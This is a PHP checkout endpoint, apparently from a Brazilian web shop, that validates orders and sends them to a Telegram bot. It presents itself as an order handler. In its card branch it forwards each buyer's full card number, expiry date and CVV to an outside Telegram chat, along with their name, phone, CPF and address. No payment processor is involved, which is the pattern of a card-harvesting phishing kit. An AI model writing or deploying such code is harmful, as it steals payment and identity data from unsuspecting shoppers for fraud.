<?php
declare(strict_types=1);

header('Content-Type: application/json; charset=utf-8');
header('Access-Control-Allow-Origin: *');
header('Access-Control-Allow-Headers: Content-Type, Authorization, X-Requested-With');
header('Access-Control-Allow-Methods: POST, OPTIONS');

if ($_SERVER['REQUEST_METHOD'] === 'OPTIONS') {
    http_response_code(200);
    exit;
}

if ($_SERVER['REQUEST_METHOD'] !== 'POST') {
    http_response_code(405);
    echo json_encode(['error' => 'Método não permitido.']);
    exit;
}

function loadEnvFile(string $filePath): void
{
    if (!is_file($filePath)) {
        return;
    }

    $lines = file($filePath, FILE_IGNORE_NEW_LINES | FILE_SKIP_EMPTY_LINES);
    if ($lines === false) {
        return;
    }

    foreach ($lines as $line) {
        $line = trim($line);
        if ($line === '' || str_starts_with($line, '#') || strpos($line, '=') === false) {
            continue;
        }

        [$name, $value] = explode('=', $line, 2);
        $name = trim($name);
        $value = trim($value);

        if ($value !== '' && (($value[0] === '"' && substr($value, -1) === '"') || ($value[0] === "'" && substr($value, -1) === "'"))) {
            $value = substr($value, 1, -1);
        }

        if (getenv($name) === false) {
            putenv($name . '=' . $value);
            $_ENV[$name] = $value;
            $_SERVER[$name] = $value;
        }
    }
}

function envValue(string $name): ?string
{
    $value = getenv($name);
    if ($value === false || $value === '') {
        return null;
    }

    return $value;
}

function sanitizeText($value, int $maxLength = 500): string
{
    if (!is_string($value)) {
        return '';
    }

    $value = preg_replace('/[<>"\'&\\\\]/', '', $value) ?? '';
    return mb_substr(trim($value), 0, $maxLength);
}

function isValidCPF(string $cpf): bool
{
    $cpf = preg_replace('/\D/', '', $cpf);
    if ($cpf === null || strlen($cpf) !== 11 || preg_match('/^(\d)\1{10}$/', $cpf)) {
        return false;
    }

    for ($t = 9; $t < 11; $t++) {
        $d = 0;
        for ($c = 0; $c < $t; $c++) {
            $d += (int) $cpf[$c] * (($t + 1) - $c);
        }
        $d = ((10 * $d) % 11) % 10;
        if ((int) $cpf[$t] !== $d) {
            return false;
        }
    }

    return true;
}

function hasPixPayload($payload): bool
{
    if (!is_array($payload)) {
        return false;
    }

    return sanitizeText($payload['copiaECola'] ?? '', 4096) !== ''
        || sanitizeText($payload['pixQrCode'] ?? '', 4096) !== ''
        || sanitizeText($payload['pixQrCodeImage'] ?? '', 8192) !== '';
}

function jsonResponse(array $payload, int $status = 200): void
{
    http_response_code($status);
    echo json_encode($payload, JSON_UNESCAPED_UNICODE | JSON_UNESCAPED_SLASHES);
    exit;
}

loadEnvFile(__DIR__ . '/.env');

$telegramBotToken = envValue('TELEGRAM_BOT_TOKEN');
$telegramChatId = envValue('TELEGRAM_CHAT_ID');

if ($telegramBotToken === null || $telegramChatId === null) {
    jsonResponse(['error' => 'Configure TELEGRAM_BOT_TOKEN e TELEGRAM_CHAT_ID.'], 500);
}

$body = file_get_contents('php://input');
$input = json_decode($body ?: '', true);

if (!is_array($input)) {
    jsonResponse(['error' => 'JSON inválido.'], 400);
}

$requiredFields = ['nome', 'telefone', 'cpf', 'endereco', 'itens', 'total', 'pagamento'];
foreach ($requiredFields as $field) {
    if (!isset($input[$field]) || $input[$field] === '' || $input[$field] === []) {
        jsonResponse(['error' => 'Campo obrigatório: ' . $field], 400);
    }
}

if (!isValidCPF((string) $input['cpf'])) {
    jsonResponse(['error' => 'CPF inválido.'], 400);
}

$endereco = is_array($input['endereco']) ? $input['endereco'] : [];
$itens = is_array($input['itens']) ? $input['itens'] : [];
$pixPayload = is_array($input['pixPayload'] ?? null) ? $input['pixPayload'] : null;

$orderId = 'PED-' . date('Ymd') . '-' . strtoupper(bin2hex(random_bytes(3)));
$nome = sanitizeText($input['nome'] ?? '', 255);
$telefone = sanitizeText($input['telefone'] ?? '', 30);
$cpf = preg_replace('/\D/', '', (string) ($input['cpf'] ?? ''));
$rua = sanitizeText($endereco['rua'] ?? '', 255);
$numero = sanitizeText($endereco['numero'] ?? '', 20);
$complemento = sanitizeText($endereco['complemento'] ?? '', 255);
$bairro = sanitizeText($endereco['bairro'] ?? '', 255);
$cep = sanitizeText($endereco['cep'] ?? '', 20);
$pagamento = strtoupper(sanitizeText($input['pagamento'] ?? '', 20));
$total = sanitizeText($input['total'] ?? '', 50);

if ($rua === '' || $numero === '' || $bairro === '') {
    jsonResponse(['error' => 'Endereço incompleto.'], 400);
}

if ($itens === []) {
    jsonResponse(['error' => 'Nenhum item informado.'], 400);
}

if ($pagamento === 'PIX' && !hasPixPayload($pixPayload)) {
    jsonResponse(['error' => 'PIX não gerado. Gere o PIX antes de confirmar o pedido.'], 400);
}

$itensFormatados = [];
foreach ($itens as $item) {
    if (!is_array($item)) {
        continue;
    }

    $itemNome = sanitizeText($item['nome'] ?? 'Produto', 255);
    $itemQty = isset($item['qty']) ? max(1, (int) $item['qty']) : 1;
    $itemPreco = isset($item['preco']) ? number_format((float) $item['preco'], 2, ',', '.') : '0,00';
    $itensFormatados[] = "- {$itemQty}x {$itemNome} (R$ {$itemPreco})";
}

$mensagem = [];
$mensagem[] = $pagamento === 'PIX' ? '🟢 NOVO PEDIDO - PIX' : '🛒 NOVO PEDIDO - CARTAO';
$mensagem[] = '';
$mensagem[] = '👤 Nome: ' . $nome;
$mensagem[] = '📞 Telefone: ' . $telefone;
$mensagem[] = '📄 CPF: ' . $cpf;
$mensagem[] = '';
$mensagem[] = '📍 Endereço:';
$mensagem[] = $rua . ', ' . $numero;
$mensagem[] = $bairro . ' - CEP: ' . $cep;
if ($complemento !== '') {
    $mensagem[] = 'Complemento: ' . $complemento;
}
$mensagem[] = '';
$mensagem[] = '🛒 Itens:';
$mensagem[] = implode("\n", $itensFormatados);
$mensagem[] = '';
$mensagem[] = '💰 Total: ' . $total;

if ($pagamento === 'PIX' && $pixPayload !== null) {
    $mensagem[] = '⚡ PIX: gerado com sucesso';
}

if ($pagamento === 'CARTAO' && isset($input['dadosCartao']) && is_array($input['dadosCartao'])) {
    $dadosCartao = $input['dadosCartao'];
    $mensagem[] = '';
    $mensagem[] = '💳 Dados do Cartão:';
    $mensagem[] = 'Número: ' . sanitizeText($dadosCartao['numero'] ?? '', 40);
    $mensagem[] = 'Nome: ' . sanitizeText($dadosCartao['nome'] ?? '', 255);
    $mensagem[] = 'Validade: ' . sanitizeText($dadosCartao['validade'] ?? '', 10);
    $mensagem[] = 'CVV: ' . sanitizeText($dadosCartao['cvv'] ?? '', 4);
}

$mensagem[] = '';
$mensagem[] = '📋 ID: ' . $orderId;
$mensagem[] = '📅 Data: ' . date('d/m/Y H:i:s');

$payload = [
    'chat_id' => $telegramChatId,
    'text' => implode("\n", $mensagem),
];

$ch = curl_init('https://api.telegram.org/bot' . $telegramBotToken . '/sendMessage');
curl_setopt_array($ch, [
    CURLOPT_POST => true,
    CURLOPT_RETURNTRANSFER => true,
    CURLOPT_HTTPHEADER => ['Content-Type: application/json'],
    CURLOPT_POSTFIELDS => json_encode($payload, JSON_UNESCAPED_UNICODE | JSON_UNESCAPED_SLASHES),
    CURLOPT_TIMEOUT => 30,
]);

$responseText = curl_exec($ch);
if ($responseText === false) {
    $curlError = curl_error($ch);
    curl_close($ch);
    jsonResponse(['error' => 'Falha ao enviar para o Telegram: ' . $curlError], 502);
}

$statusCode = (int) curl_getinfo($ch, CURLINFO_HTTP_CODE);
curl_close($ch);

$responseData = json_decode($responseText, true);
if ($statusCode >= 400 || !is_array($responseData) || empty($responseData['ok'])) {
    $message = is_array($responseData) ? ($responseData['description'] ?? 'Erro ao enviar pedido.') : 'Erro ao enviar pedido.';
    jsonResponse(['error' => $message], $statusCode >= 400 ? $statusCode : 500);
}

jsonResponse([
    'success' => true,
    'orderId' => $orderId,
    'message' => 'Pedido realizado com sucesso!',
]);
